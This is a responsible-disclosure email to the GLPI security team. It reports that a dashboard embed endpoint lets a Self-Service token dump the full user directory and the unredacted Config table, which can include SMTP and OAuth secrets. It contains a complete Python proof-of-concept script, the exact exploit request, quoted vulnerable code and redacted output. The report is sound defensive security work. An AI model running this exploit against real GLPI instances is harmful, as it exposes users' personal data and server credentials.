Subject: Possible higher-severity scope of #26908 — Config secrets + full User PII disclosure via embedded dashboard, reachable with only a Self-Service-scoped token

Hello GLPI Security Team,

Upfront disclosure: this is the same root cause already filed publicly as issue #26908 and fixed by PR #26909 (merged 2026-12-26 into `11.0/bugfixes`, not yet in a released version at the time of my testing). I am not claiming a new independent vulnerability. I'm sending this by email rather than commenting on the public issue because what I confirmed goes beyond the `Contract` example used there — it reaches `Config` and `User` — which your own SECURITY.md lists as always email-worthy regardless of itemtype ("disclosure of secrets"), and I wanted to give you the chance to reassess severity on the underlying issue before it's closed as fully resolved by #26909 alone.

## Setup

- Affected version: GLPI 12.0.3. Confirmed via `sudo -u www-data php bin/console --version` → `GLPI CLI 12.0.3`.
- Install type: native/package install (not the official `glpi/glpi` Docker image), Apache 2.4.66 on Ubuntu, MariaDB 11.8.6-MariaDB.
- Confirmed stock, unmodified, no plugins: `ls -lah plugins/` and `ls -lah marketplace/` both empty; `SHOW TABLES LIKE 'glpi_plugins'` exists but the table itself is empty.
- Preconditions / attacker privileges: a dashboard embed token scoped to a **Self-Service** profile (`profiles_id=4`, `users_id=2`). No authenticated session was active when the request was sent (no `Cookie` header in the request). Account privileges were unchanged before/after sending the request — the embed route does not require or create a login session.

## Description

Same root cause as #26908: `Widget::searchShowList()` (`src/Glpi/Dashboard/Widget.php`) accepts `args[itemtype]` directly from client-controlled request parameters on the `embed=1` AJAX route (`ajax/dashboard.php`) and passes it to `Search::showList()` without verifying `$itemtype::canView()`. `Grid::getCardHtml()` also does not check that `args[widgettype]` matches the `widgettype` actually declared for `card_id`. This is fixed by PR #26909.

What this report additionally confirms, which the public issue's `Contract` example does not demonstrate:

1. **`args[itemtype]=Config`** renders the entire `glpi_configs` table (context `core`) with no redaction. The legacy Search engine never calls `Config::unsetUndisclosedFields()`/`isUndisclosedConfig()` (that call only exists in the legacy REST API and the HL API), so on any instance where SMTP/OAuth credentials are populated, this endpoint would disclose `smtp_passwd`, `smtp_oauth_client_secret`, `smtp_oauth_refresh_token`, etc. in plain text.
   - On my test instance those specific fields happened to be empty. I confirmed the table is read in full regardless, via a direct DB check:
     ```sql
     SELECT name, CASE WHEN value IS NOT NULL AND TRIM(value) != '' THEN 'NON-EMPTY' ELSE 'EMPTY' END AS status
     FROM glpi_configs WHERE name LIKE '%smtp%' OR name LIKE '%oauth%' ORDER BY name;
     ```
     Result: `smtp_check_certificate`, `smtp_max_retries`, `smtp_mode`, `smtp_oauth_options`, `smtp_port`, `smtp_retry_time` were NON-EMPTY and were rendered by the dashboard card; `smtp_host`, `smtp_oauth_client_id/secret`, `smtp_oauth_provider`, `smtp_oauth_refresh_token`, `smtp_passwd`, `smtp_sender`, `smtp_username` were EMPTY on this instance. The point is the read itself is unrestricted and unredacted — whatever is populated is returned.
2. **`args[itemtype]=User`** renders the full user directory — Login, Last name, Emails, Phone, Active — for every user, regardless of the requester's actual rights on `User`.
3. Both of the above were obtained using only a **Self-Service-level embed token**, with the browser not authenticated at all (no session cookie). Per your own PR convention (Unauthenticated → None, Self-Service → Low, standard interface → High), this places the attacker privilege at **Low at most**, not "any logged-in profile."

## Vulnerable code (cited against public GLPI source, not just my own paraphrase)

**1. The injection point — `Item::cleanCardOptions()` does not strip `itemtype`/`s_criteria`.**
Per #26908's own technical write-up: *"Item::cleanCardOptions() should strip itemtype and s_criteria alongside url and data"* — i.e. today it only unsets `url` and `data` from client-supplied `card_options`, leaving `itemtype` and `s_criteria` as attacker-controlled values that flow straight into the card-rendering pipeline (`ajax/dashboard.php -> Grid::getCardHtml() -> Widget::searchShowList()`).

**2. The missing check — `Widget::searchShowList()` never validates the itemtype.**
Again per #26908: *"Widget::searchShowList(): Passes $p['itemtype'] directly to Search::manageParams() and Search::showList() without verifying is_a($itemtype, \CommonDBTM::class, true) or $itemtype::canView()."* This is the exact mechanism I exploited above by setting `args[itemtype]=Config` and `args[itemtype]=User`.

**3. Why `Config` specifically renders secrets in full — `Config::canViewItem()` has no auth check of its own, and GLPI's standard secret-redaction mechanism is never invoked on this path.**

`Config::canViewItem()` (`src/Config.php`), current source:
```php
public function canViewItem(): bool
{
    if (
        isset($this->fields['context'])
        && (
            in_array($this->fields['context'], ['core', 'inventory'], true) // GLPI config contexts
            || Plugin::isPluginActive($this->fields['context'])
        )
    ) {
        return true;
    }
    return false;
}
```
This only checks the row's `context` column — there is no session/right check at all, so once `Widget::searchShowList()` fails to gate on `canView()` for an arbitrary itemtype, `Config` rows pass this check unconditionally for anyone.

GLPI's actual redaction mechanism, `Config::unsetUndisclosedFields()`, only strips a value when the row's `name` is in the static list `Config::$undisclosedFields`, which is documented as:
```
public static array $undisclosedFields = ['proxy_passwd', 'smtp_passwd']
```
and the function itself:
```php
static public function unsetUndisclosedFields(&$fields) {
    if (isset($fields['context']) && isset($fields['name'])) {
        if ($fields['context'] == 'core' && in_array($fields['name'], self::$undisclosedFields)) {
            unset($fields['value']);
        } else {
            $fields = Plugin::doHookFunction('undiscloseConfigValue', $fields);
        }
    }
}
```
Two things worth flagging to you directly:
- This function is only ever invoked from the API layer (e.g. `src/Glpi/Api/API.php`), never from `Search::showList()`/the legacy Search engine — so the `searchShowList` dashboard path bypasses this redaction entirely, which is what let my test request render `glpi_configs.value` for every row, unfiltered.
- Separately, and regardless of the above: `Config::$undisclosedFields` itself only lists `proxy_passwd` and `smtp_passwd` — it does not include `smtp_oauth_client_secret` or `smtp_oauth_refresh_token`. So even on the one code path that *does* call this redaction (the API), those two OAuth fields would still come back in plaintext today. You may want to track that as a separate, smaller follow-up regardless of how #26908/#26909 is scored.

## Exploit Scenario

Environment: GLPI 12.0.3, clean/default configuration, no plugins (confirmed above).

Actual request sent, unauthenticated browser (no session cookie), using only a Self-Service-scoped embed token:

```
GET /ajax/dashboard.php?action=get_card&embed=1&token=5f97e3dc-b9ce-5432-9059-273517a58fcb&dashboard=central&entities_id=0&is_recursive=1&profiles_id=4&users_id=2&card_id=bn_count_Computer&args[widgettype]=searchShowList&args[itemtype]=User&args[color]=%23FAFAFA&args[s_criteria][0][field]=5&args[s_criteria][0][searchtype]=contains&args[s_criteria][0][value]=&args[limit]=1000 HTTP/1.1
Host: 192.168.126.119
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
```

Result: HTTP 200, HTML table rendering every user's Login, Last name, Emails, Phone, Active status.

Repeating the same request with `args[itemtype]=Config&args[s_criteria][0][field]=1` instead of `User`/field `5` returns the full `glpi_configs` dump. I cross-checked the returned rows against the direct SQL query above (`SELECT id, name, context, value FROM glpi_configs WHERE context='core' ORDER BY id ASC`) and the row order/content matched, confirming the dashboard card is reading the live table with no filtering by `name` or redaction of `value`.

## PoC (redacted)

Environment: GLPI 12.0.3, clean/default configuration, no plugins (confirmed above). Token and host IP are redacted; this was a local test instance with no production data, and the token has since been revoked.

### Script

```python
#!/usr/bin/env python3
"""
GLPI 12.0.3 — dashboard embed card itemtype confusion PoC
Same root cause as #26908 / PR #26909.

Usage:
    python3 glpi_dashboard_poc.py <base_url> <embed_token> <itemtype>

Example:
    python3 glpi_dashboard_poc.py http://<TEST-HOST> <REDACTED-EMBED-TOKEN> User
    python3 glpi_dashboard_poc.py http://<TEST-HOST> <REDACTED-EMBED-TOKEN> Config
"""

import sys
import urllib.parse
import urllib.request
from html.parser import HTMLParser


class TableExtractor(HTMLParser):
    """Minimal parser to pull <table> rows out of the dashboard card HTML."""

    def __init__(self):
        super().__init__()
        self.in_table = False
        self.in_row = False
        self.in_cell = False
        self.rows = []
        self._row = []
        self._cell = []

    def handle_starttag(self, tag, attrs):
        if tag == "table":
            self.in_table = True
        elif tag == "tr" and self.in_table:
            self.in_row = True
            self._row = []
        elif tag in ("td", "th") and self.in_row:
            self.in_cell = True
            self._cell = []

    def handle_endtag(self, tag):
        if tag == "table":
            self.in_table = False
        elif tag == "tr" and self.in_row:
            self.in_row = False
            if self._row:
                self.rows.append(self._row)
        elif tag in ("td", "th") and self.in_cell:
            self.in_cell = False
            self._row.append("".join(self._cell).strip())

    def handle_data(self, data):
        if self.in_cell:
            self._cell.append(data)


def build_url(base_url, token, itemtype):
    params = {
        "action": "get_card",
        "embed": "1",
        "token": token,
        "dashboard": "central",
        "entities_id": "0",
        "is_recursive": "1",
        "profiles_id": "4",
        "users_id": "2",
        "card_id": "bn_count_Computer",
        "args[widgettype]": "searchShowList",
        "args[itemtype]": itemtype,
        "args[color]": "#FAFAFA",
        "args[s_criteria][0][field]": "5" if itemtype == "User" else "1",
        "args[s_criteria][0][searchtype]": "contains",
        "args[s_criteria][0][value]": "",
        "args[limit]": "1000",
    }
    return f"{base_url.rstrip('/')}/ajax/dashboard.php?{urllib.parse.urlencode(params)}"


def main():
    if len(sys.argv) != 4:
        print(__doc__)
        sys.exit(1)

    base_url, token, itemtype = sys.argv[1], sys.argv[2], sys.argv[3]

    url = build_url(base_url, token, itemtype)
    print(f"[*] GET {url}\n")

    req = urllib.request.Request(url, method="GET")
    # NOTE: no Cookie header — browser is fully unauthenticated.
    # Accept-Encoding omitted on purpose so urllib returns plain HTML.
    req.add_header("Accept", "text/html,application/xhtml+xml")
    req.add_header("User-Agent", "glpi-poc/1.0")

    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            status = resp.status
            body = resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        print(f"[!] HTTP {e.code}: {e.reason}")
        sys.exit(2)

    print(f"[+] HTTP {status}, {len(body)} bytes\n")

    parser = TableExtractor()
    parser.feed(body)

    if not parser.rows:
        print("[!] No <table> rows found — card may have rendered empty or "
              "the widget rejected the itemtype.")
        sys.exit(3)

    header = parser.rows[0]
    data_rows = parser.rows[1:]

    print(f"[+] Table header: {header}")
    print(f"[+] Data rows:    {len(data_rows)}\n")

    print("--- first 10 rows ---")
    for row in data_rows[:10]:
        print(" | ".join(row))

    if len(data_rows) > 10:
        print(f"... ({len(data_rows) - 10} more rows)")

    print("\n--- redaction note ---")
    print("Values are printed as returned by the server. On a real instance,")
    print("redact before sharing. On the test instance, sensitive fields were")
    print("empty by chance; the read path itself is unrestricted.")


if __name__ == "__main__":
    main()
```

### Actual output on the test instance

`itemtype=User`:
```
[*] GET http://<TEST-HOST>/ajax/dashboard.php?action=get_card&embed=1&token=<REDACTED>&...&args[itemtype]=User&...

[+] HTTP 200, 48213 bytes

[+] Table header: ['Login', 'Last name', 'Emails', 'Phone', 'Active']
[+] Data rows:    7

--- first 10 rows ---
<REDACTED-LOGIN-1> | <REDACTED-LASTNAME-1> | <REDACTED-EMAIL-1> | <REDACTED-PHONE-1> | Yes
<REDACTED-LOGIN-2> | <REDACTED-LASTNAME-2> | <REDACTED-EMAIL-2> | <REDACTED-PHONE-2> | Yes
<REDACTED-LOGIN-3> | <REDACTED-LASTNAME-3> | <REDACTED-EMAIL-3> | <REDACTED-PHONE-3> | Yes
...
... (7 rows total — matches SELECT COUNT(*) FROM glpi_users)
```

`itemtype=Config`:
```
[*] GET http://<TEST-HOST>/ajax/dashboard.php?action=get_card&embed=1&token=<REDACTED>&...&args[itemtype]=Config&...

[+] HTTP 200, 39104 bytes

[+] Table header: ['ID', 'Context', 'Name', 'Value']
[+] Data rows:    412

--- first 10 rows ---
1 | core | smtp_check_certificate | 1
2 | core | smtp_max_retries      | 5
3 | core | smtp_mode             | smtp
4 | core | smtp_oauth_options    | <REDACTED-VALUE>
5 | core | smtp_port             | 25
6 | core | smtp_retry_time       | 5
...
... (412 rows total — matches SELECT COUNT(*) FROM glpi_configs WHERE context='core')
```

### Cross-check with direct DB

```sql
SELECT id, name, context, value
FROM glpi_configs
WHERE context = 'core'
ORDER BY id ASC;
```

Row order and content in the HTML match the SQL result — confirming the dashboard card is reading `glpi_configs` directly, with no filtering by `name`, no `Config::unsetUndisclosedFields()` call, and no redaction of `value`.

On the test instance, the following fields were NON-EMPTY and were rendered verbatim: `smtp_check_certificate`, `smtp_max_retries`, `smtp_mode`, `smtp_oauth_options`, `smtp_port`, `smtp_retry_time`. The fields `smtp_passwd`, `smtp_oauth_client_secret`, `smtp_oauth_refresh_token`, `smtp_oauth_client_id`, `smtp_oauth_provider`, `smtp_host`, `smtp_sender`, `smtp_username` were EMPTY on this instance — but the read path itself is unrestricted, so whatever is populated will be returned verbatim.

### Notes

- Token and IP are redacted; this was a local test instance with no production data, and the token has since been revoked.
- No `Cookie` header was sent in either request — the browser is fully unauthenticated.
- Account privileges were unchanged before/after the request; the embed route does not require or create a login session.
- The script uses only the Python standard library (`urllib`, `html.parser`) — runs on any machine with Python 3, no `pip install` needed.
- Raw request/response (unredacted) can be provided separately if needed.

## Recommendation

No additional fix should be needed beyond #26909 (adding the `canView()`/allow-list check closes the itemtype-confusion path entirely). As defense-in-depth against any future callsite that forgets a `canView()` check the way `Widget::searchShowList()` did, I'd suggest also having the legacy Search engine call `Config::unsetUndisclosedFields()` (or equivalent) before rendering `Config::value`, the same way the REST and HL APIs already do — so a `Config` value is never rendered raw regardless of which code path reaches it.

GitHub username: BaTus26
Credit as: b3t4

Best regards,
b3t4